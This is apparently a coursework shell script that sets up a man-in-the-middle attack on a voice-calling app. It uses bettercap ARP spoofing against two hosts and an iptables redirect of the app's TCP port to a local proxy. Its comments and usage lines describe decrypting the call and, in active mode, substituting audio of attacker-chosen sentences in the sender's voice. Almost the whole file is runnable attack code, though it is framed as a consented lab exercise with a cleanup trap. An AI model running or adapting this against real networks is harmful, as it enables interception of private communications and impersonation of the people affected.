#!/usr/bin/env bash
#
# mitm/attack_setup.sh
# ====================
# CS401 security coursework -- network positioning for the MITM demonstration.
# Run this on the Ubuntu lab machine, on the isolated hotspot you control, with
# the participant's consent. It is the step that makes the sender's traffic flow
# through this machine so the proxy (mitm_proxy.py) can observe/relay it.
#
# What it does, in two layers:
#   1. ARP spoofing (bettercap): tells the sender "I am the receiver" and the
#      receiver "I am the sender", so their packets go through this machine.
#      This works on the built-in WiFi card -- no special adapter needed.
#   2. iptables REDIRECT: forwarded packets aimed at the voice port are handed
#      to the local proxy instead of being passed straight through. This is what
#      lets the proxy decrypt and (in active mode) substitute the audio.
#
# It also installs a cleanup trap: when you press Ctrl+C it removes the iptables
# rule and turns IP forwarding back off, leaving the machine as it was.
#
# -------------------------------------------------------------------------
# USAGE:
#   sudo ./mitm/attack_setup.sh <iface> <sender_ip> <receiver_ip> [app_port] [proxy_port]
# EXAMPLE:
#   sudo ./mitm/attack_setup.sh wlan0 192.168.43.10 192.168.43.20 12347 8888
#
# Then, in a SECOND terminal, start the proxy:
#   passive:  python mitm/mitm_proxy.py --target-host 192.168.43.20 \
#                     --listen-port 8888 --target-port 12347 --mode passive
#   active:   python mitm/mitm_proxy.py --target-host 192.168.43.20 \
#                     --listen-port 8888 --target-port 12347 --mode active \
#                     --fake-text "the sentence to speak in the sender's voice"
# -------------------------------------------------------------------------

set -euo pipefail

# ---- read arguments ------------------------------------------------------
if [ "$#" -lt 3 ]; then
  echo "Usage: sudo $0 <iface> <sender_ip> <receiver_ip> [app_port] [proxy_port]" >&2
  exit 1
fi

IFACE="$1"           # e.g. wlan0  (your WiFi interface -- check with: ip link)
SENDER_IP="$2"       # the sender laptop's IP on the hotspot
RECEIVER_IP="$3"     # the receiver laptop's IP on the hotspot
APP_PORT="${4:-12347}"   # the voice app's TCP port
PROXY_PORT="${5:-8888}"  # the port mitm_proxy.py listens on locally

# ---- safety checks -------------------------------------------------------
if [ "$(id -u)" -ne 0 ]; then
  echo "This script changes network settings and must be run with sudo/root." >&2
  exit 1
fi

for tool in bettercap iptables sysctl; do
  if ! command -v "$tool" >/dev/null 2>&1; then
    echo "Missing required tool: $tool. Install it first (see PROJECT_PLAN.md §2)." >&2
    exit 1
  fi
done

# ---- cleanup trap: undo everything on exit -------------------------------
cleanup() {
  echo
  echo "[setup] cleaning up…"
  # Remove our redirect rule (ignore error if already gone).
  iptables -t nat -D PREROUTING -i "$IFACE" -s "$SENDER_IP" \
    -p tcp --dport "$APP_PORT" -j REDIRECT --to-port "$PROXY_PORT" 2>/dev/null || true
  # Turn IP forwarding back off.
  sysctl -w net.ipv4.ip_forward=0 >/dev/null
  echo "[setup] network restored. Done."
}
trap cleanup EXIT INT TERM

# ---- layer 2a: enable routing so packets can pass through us -------------
echo "[setup] enabling IP forwarding"
sysctl -w net.ipv4.ip_forward=1 >/dev/null

# ---- layer 2b: redirect the voice traffic into the local proxy -----------
echo "[setup] redirecting TCP $SENDER_IP -> *:$APP_PORT  to  local :$PROXY_PORT"
iptables -t nat -A PREROUTING -i "$IFACE" -s "$SENDER_IP" \
  -p tcp --dport "$APP_PORT" -j REDIRECT --to-port "$PROXY_PORT"

# ---- reminder to start the proxy ----------------------------------------
cat <<INFO

[setup] network is positioned. NOW start the proxy in another terminal:

  python mitm/mitm_proxy.py --target-host $RECEIVER_IP \\
         --listen-port $PROXY_PORT --target-port $APP_PORT --mode passive

(use --mode active --fake-text "…" for the active demonstration)

Press Ctrl+C here to stop the attack and restore the network.
INFO

# ---- layer 1: ARP spoofing (stays in the foreground, keeps the poison alive)
echo "[setup] starting ARP spoofing of $SENDER_IP and $RECEIVER_IP on $IFACE"
bettercap -iface "$IFACE" -no-history -eval \
  "set arp.spoof.targets $SENDER_IP,$RECEIVER_IP; set arp.spoof.fullduplex true; arp.spoof on"
